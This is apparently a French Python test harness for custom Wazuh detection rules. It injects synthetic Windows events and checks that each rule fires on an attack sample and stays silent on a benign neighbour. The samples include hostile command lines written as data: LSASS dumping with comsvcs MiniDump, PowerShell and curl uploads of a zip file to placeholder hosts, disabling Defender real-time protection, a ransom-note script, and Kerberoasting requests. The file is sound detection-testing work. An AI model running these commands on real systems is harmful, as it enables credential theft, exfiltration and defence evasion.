"""Cas de test de rules/hc_socle.xml, joués dans un Wazuh 4.14.4 d'origine jetable (tests/lancer-banc.sh).
Chaque règle : un cas qui DOIT la déclencher, et un cas voisin (bruit réel observé en production) qui ne doit PAS.
Injection par la file d'entrée du moteur, au format de l'agent Windows (la logtest ne décode pas l'eventchannel)."""
import sys
from xml.sax.saxutils import escape

import json
import os
import socket

ALERTES = "/var/ossec/logs/alerts/alerts.json"
QUEUE = "/var/ossec/queue/sockets/queue"


def envoyer(ev, jeton=None):
    """Injecte l'événement dans la file d'entrée du moteur (« f » = événement Windows, comme l'agent) et rend
    la règle de l'alerte produite (None si aucune alerte). La logtest ne décode pas les événements Windows."""
    import time
    marque = f"hc-{time.time_ns()}"
    ev = dict(ev, Message=marque)
    taille = os.path.getsize(ALERTES) if os.path.exists(ALERTES) else 0
    s = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
    s.connect(QUEUE)
    s.send(("f:EventChannel:" + json.dumps(ev)).encode())
    s.close()
    for _ in range(40):
        time.sleep(0.25)
        if os.path.exists(ALERTES) and os.path.getsize(ALERTES) > taille:
            with open(ALERTES, encoding="utf-8") as f:
                f.seek(taille)
                for ligne in f:
                    if marque in ligne and ligne.endswith("\n"):
                        return jeton, json.loads(ligne)["rule"]["id"]
    return jeton, None



ko = 0


def ev(eid, data, canal="Security", fournisseur="Microsoft-Windows-Security-Auditing", niveau=0, echec=False):
    kw = "0x8010000000000000" if echec else ("0x8020000000000000" if canal == "Security" else "0x8000000000000000")
    champs = "".join(f"<Data Name='{k[0].upper() + k[1:]}'>{escape(v)}</Data>" for k, v in data.items())
    xml = ("<Event xmlns='http://schemas.microsoft.com/win/2004/08/events/event'><System>"
           f"<Provider Name='{fournisseur}'/>"
           f"<EventID>{eid}</EventID><Version>0</Version><Level>{niveau}</Level><Task>0</Task><Opcode>0</Opcode>"
           f"<Keywords>{kw}</Keywords><TimeCreated SystemTime='2026-01-01T08:00:00.0000000Z'/>"
           "<EventRecordID>1</EventRecordID><Correlation/><Execution ProcessID='700' ThreadID='800'/>"
           f"<Channel>{canal}</Channel><Computer>SRV-LAB01.lab.example</Computer><Security/></System>"
           f"<EventData>{champs}</EventData></Event>")
    return {"Message": "test", "Event": xml}


def sysmon1(image, cmd, user="LAB\\test.user"):
    return ev(1, {"ruleName": "-", "utcTime": "2026-01-01 08:00:00.000", "processGuid": "{1}", "processId": "4242",
                  "image": image, "commandLine": cmd, "currentDirectory": "C:\\", "user": user,
                  "logonId": "0x1", "integrityLevel": "High", "hashes": "SHA256=00", "parentImage":
                  "C:\\Windows\\System32\\cmd.exe", "parentCommandLine": "cmd.exe", "company": "Microsoft Corporation"},
              canal="Microsoft-Windows-Sysmon/Operational", fournisseur="Microsoft-Windows-Sysmon", niveau=4)


def verifier(nom, attendu, obtenu):
    """attendu « 2003xx » = cette règle ; « !2003xx » = n'importe quoi SAUF cette règle."""
    global ko
    ok = (obtenu != attendu[1:]) if attendu.startswith("!") else (obtenu == attendu)
    print(("ok    " if ok else "ÉCHEC ") + f"{nom:58} attendu {attendu:8} obtenu {obtenu}")
    ko |= not ok


r = lambda e: envoyer(e)[1]
GRP = {"memberName": "CN=pirate,CN=Users,DC=lab,DC=example", "memberSid": "S-1-5-21-1-2-3-9999", "subjectUserSid": "S-1-5-21-1-2-3-500",
       "subjectUserName": "adm.test", "subjectDomainName": "LAB", "subjectLogonId": "0x1", "privilegeList": "-"}
verifier("1. ajout aux Opérateurs de sauvegarde (S-1-5-32-551)", "200375",
         r(ev(4732, dict(GRP, targetUserName="Opérateurs de sauvegarde", targetDomainName="Builtin", targetSid="S-1-5-32-551"))))
verifier("1. ajout aux Utilisateurs (S-1-5-32-545) : pas socle", "!200375",
         r(ev(4732, dict(GRP, targetUserName="Utilisateurs", targetDomainName="Builtin", targetSid="S-1-5-32-545"))))
verifier("1. ajout aux Administrateurs : règle d'origine 60154", "60154",
         r(ev(4732, dict(GRP, targetUserName="Administrateurs", targetDomainName="Builtin", targetSid="S-1-5-32-544"))))

CPT = {"targetUserName": "nouveau.compte", "targetDomainName": "LAB", "targetSid": "S-1-5-21-1-2-3-7777",
       "subjectUserSid": "S-1-5-21-1-2-3-500", "subjectUserName": "adm.test", "subjectDomainName": "LAB", "subjectLogonId": "0x1",
       "samAccountName": "nouveau.compte", "userPrincipalName": "-"}
verifier("2. création de compte 4720", "200376", r(ev(4720, CPT)))
verifier("2. réactivation 4722 : reste 60109", "60109", r(ev(4722, CPT)))

VER = {"targetUserName": "Invité", "targetDomainName": "SRV-LAB01", "targetSid": "S-1-5-21-1-2-3-501",
       "subjectUserSid": "S-1-5-18", "subjectUserName": "SRV-LAB01$", "subjectDomainName": "LAB", "subjectLogonId": "0x3e7"}
verifier("3. verrouillage du compte Invité", "200377", r(ev(4740, VER)))
verifier("3. verrouillage svc_sauvegarde_adm", "200377", r(ev(4740, dict(VER, targetUserName="svc_sauvegarde_adm"))))
verifier("3. verrouillage d'un utilisateur ordinaire : 60115", "60115", r(ev(4740, dict(VER, targetUserName="jean.martin"))))
verifier("3. verrouillage ADAMANTIN.TEST (pas « adm ») : 60115", "60115", r(ev(4740, dict(VER, targetUserName="ADAMANTIN.TEST"))))

SVC = {"serviceName": "TestSvc", "imagePath": "cmd.exe /c echo TEST > C:\\Test\\x.txt",
       "serviceType": "service en mode utilisateur", "startType": "démarrage à la demande", "accountName": "LocalSystem"}
S = dict(canal="System", fournisseur="Service Control Manager", niveau=4)
verifier("4. service « cmd.exe /c » (PsExec-like)", "200378", r(ev(7045, SVC, **S)))
verifier("4. service PSEXESVC (92650 d'origine, niveau 12, ou socle)", "200378", (lambda x: "200378" if x in ("200378", "92650") else x)(r(ev(7045, dict(SVC, serviceName="PSEXESVC", imagePath="%SystemRoot%\\PSEXESVC.exe"), **S))))
verifier("4. service Defender KslD.sys : 61138", "61138", r(ev(7045, dict(SVC, serviceName="KslD", imagePath="system32\\drivers\\wd\\KslD.sys"), **S)))
verifier("4. service Defender MpKsl (ProgramData\\…\\.sys) : 61138", "61138", r(ev(7045, dict(SVC, serviceName="MpKsl07d7c1ec",
         imagePath="C:\\ProgramData\\Microsoft\\Windows Defender\\Definition Updates\\{9C3}\\MpKslDrv.sys"), **S)))
verifier("4. service Google Updater : 61138", "61138", r(ev(7045, dict(SVC, serviceName="GoogleUpdaterService",
         imagePath='"C:\\Program Files (x86)\\Google\\GoogleUpdater\\157.0.8089.0\\updater.exe" --system --windows-service'), **S)))

D = dict(canal="Microsoft-Windows-Windows Defender/Operational", fournisseur="Microsoft-Windows-Windows Defender", niveau=4)
verifier("5. Defender : protection en temps réel coupée (5001)", "200379", r(ev(5001, {"productName": "Antivirus Microsoft Defender", "productVersion": "4.18"}, **D)))

TACHE = {"subjectUserSid": "S-1-5-21-1-2-3-4444", "subjectUserName": "test.user", "subjectDomainName": "LAB",
         "subjectLogonId": "0x1", "taskName": "\\TestTask", "taskContent": "<Task/>"}
verifier("6. tâche planifiée créée par une personne (4698)", "200380", r(ev(4698, TACHE)))
verifier("6. tâche créée par le compte machine : pas socle", "60228", r(ev(4698, dict(TACHE, subjectUserName="SRV-LAB02$",
         taskName="\\Microsoft\\Windows\\UpdateOrchestrator\\AC Power Download"))))

verifier("7. schtasks /create (Sysmon 1, création de tâche)", "200381", r(sysmon1("C:\\Windows\\System32\\schtasks.exe",
         'schtasks  /create /tn "TestTask" /tr "powershell.exe -WindowStyle Hidden -File C:\\x\\t.ps1" /sc daily /st 23:59 /f')))
verifier("7. schtasks /query : pas socle", "!200381", r(sysmon1("C:\\Windows\\System32\\schtasks.exe", "schtasks.exe /query /v /fo csv")))

verifier("8. Invoke-WebRequest -Method POST -InFile", "200382", r(sysmon1("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         "powershell.exe -NoProfile -WindowStyle Hidden -Command \"try { Invoke-WebRequest -Uri 'https://x/upload' -Method POST -InFile 'C:\\t\\a.zip' -UseBasicParsing }\"")))
verifier("8. curl.exe -T", "200382", r(sysmon1("C:\\Windows\\System32\\curl.exe", 'curl.exe -k -s -o NUL -w "HTTP %{http_code}" -T C:\\t\\a.zip https://x/up')))
verifier("8. curl.exe simple (lecture d'IP) : pas socle", "!200382", r(sysmon1("C:\\Windows\\System32\\curl.exe", "curl.exe -s https://ifconfig.me")))
verifier("8. Invoke-WebRequest de téléchargement : pas socle", "!200382", r(sysmon1("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         "powershell -c Invoke-WebRequest -Uri https://x/f.exe -OutFile C:\\t\\f.exe")))

PS = dict(canal="Microsoft-Windows-PowerShell/Operational", fournisseur="Microsoft-Windows-PowerShell", niveau=5)
verifier("9. script PowerShell -InFile (4104)", "200383", r(ev(4104, {"messageNumber": "1", "messageTotal": "1",
         "scriptBlockText": "Invoke-WebRequest -Uri 'https://x/u' -Method POST -InFile 'C:\\t\\a.zip'", "scriptBlockId": "{a1}", "path": ""}, **PS)))
verifier("9. script PowerShell banal (4104) : pas socle", "!200383", r(ev(4104, {"messageNumber": "1", "messageTotal": "1",
         "scriptBlockText": "Get-Service | Where-Object Status -eq Running", "scriptBlockId": "{a2}", "path": ""}, **PS)))

KRB = {"targetUserName": "roaster@LAB.EXAMPLE", "targetDomainName": "LAB.EXAMPLE", "serviceSid": "S-1-5-21-1-2-3-1500",
       "ticketOptions": "0x40810000", "ticketEncryptionType": "0x17", "ipAddress": "::ffff:172.16.13.66", "ipPort": "50123",
       "status": "0x0", "logonGuid": "{0}", "transmittedServices": "-"}
vus = [r(ev(4769, dict(KRB, serviceName=f"svc_appli{i}"))) for i in range(6)]
print("      6 services RC4 différents ->", vus)
verifier("10. Kerberoasting : 6 services RC4 distincts en 5 min", "200385", "200385" if "200385" in vus else str(vus))
vus = [r(ev(4769, dict(KRB, targetUserName="appli.rc4@LAB.EXAMPLE", serviceName="svc_unique"))) for i in range(6)]
verifier("10. une application RC4 vers UN service : pas socle", "!200385", "200385" if "200385" in vus else str(vus[-1]))
vus = [r(ev(4769, dict(KRB, targetUserName="aes.user@LAB.EXAMPLE", serviceName=f"svc_aes{i}", ticketEncryptionType="0x12"))) for i in range(6)]
verifier("10. 6 services en AES (0x12) : pas socle", "!200385", "200385" if "200385" in vus else str(vus[-1]))

# 12. Vol d'identifiants, désactivation de Defender, rançongiciel
verifier("12. rundll32 comsvcs MiniDump (Sysmon 1)", "200386", r(sysmon1("C:\\Windows\\System32\\rundll32.exe",
         "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 4242 C:\\t\\n.dmp full")))
verifier("12. rundll32 banal : pas 200386", "!200386", r(sysmon1("C:\\Windows\\System32\\rundll32.exe", "rundll32.exe shell32.dll,Control_RunDLL")))
verifier("12. Set-MpPreference -DisableRealtimeMonitoring $true (4104)", "200388", r(ev(4104, {"messageNumber": "1", "messageTotal": "1",
         "scriptBlockText": "Set-MpPreference -DisableRealtimeMonitoring $true; (Get-MpComputerStatus).RealTimeProtectionEnabled", "scriptBlockId": "{a5}", "path": ""}, **PS)))
verifier("12. code du module Defender (bruit réel) : pas 200388", "!200388", r(ev(4104, {"messageNumber": "1", "messageTotal": "1",
         "scriptBlockText": "function Set-MpPreference { param([bool] ${DisableRealtimeMonitoring}) if ($PSBoundParameters.ContainsKey('DisableRealtimeMonitoring')) { } }", "scriptBlockId": "{a6}", "path": ""}, **PS)))
verifier("12. note de rançon dans un script (4104)", "200391", r(ev(4104, {"messageNumber": "1", "messageTotal": "1",
         "scriptBlockText": "Get-ChildItem $d | Rename-Item -NewName { $_.Name + '.enc' }; Set-Content -Path \"$d\\HOW_TO_DECRYPT_FILES.txt\" -Value x", "scriptBlockId": "{a7}", "path": ""}, **PS)))

verifier("12. note de rançon + Get-ChildItem (règle d'origine 91819 d'abord)", "200391", r(ev(4104, {"messageNumber": "1", "messageTotal": "1",
         "scriptBlockText": "Get-ChildItem C:\\Data -Recurse | Out-Null; Set-Content -Path C:\\Data\\HOW_TO_DECRYPT.txt -Value x", "scriptBlockId": "{a8}", "path": ""}, **PS)))
verifier("12. MiniDump comsvcs dans un script (4104)", "200387", r(ev(4104, {"messageNumber": "1", "messageTotal": "1",
         "scriptBlockText": "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\t\\l.dmp full", "scriptBlockId": "{a9}", "path": ""}, **PS)))

# 13. Defender : titre lisible (champs avec espace)
def description(e):
    import time
    marque = f"hc-{time.time_ns()}"; e = dict(e, Message=marque)
    taille = os.path.getsize(ALERTES)
    s = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM); s.connect(QUEUE); s.send(("f:EventChannel:" + json.dumps(e)).encode()); s.close()
    for _ in range(40):
        time.sleep(0.25)
        with open(ALERTES, encoding="utf-8") as f:
            f.seek(taille)
            for l in f:
                if marque in l: d = json.loads(l)["rule"]; return d["id"], d["description"]
    return None, None
DEF = {"product Name": "Antivirus Microsoft Defender", "threat Name": "Virus:DOS/EICAR_Test_File", "severity Name": "Grave",
       "category Name": "Virus", "path": "file:_C:\\Test\\eicar.com", "execution Name": "Suspendu", "detection User": "AUTORITE NT\\Système"}
rid, desc = description(ev(1116, DEF, canal="Microsoft-Windows-Windows Defender/Operational", fournisseur="Microsoft-Windows-Windows Defender", niveau=3))
print("      titre :", desc)
verifier("13. Defender 1116 : règle 200393", "200393", rid)
verifier("13. Defender 1116 : nom de la menace dans le titre", "oui", "oui" if desc and "EICAR_Test_File" in desc else "non")

sys.exit(ko)
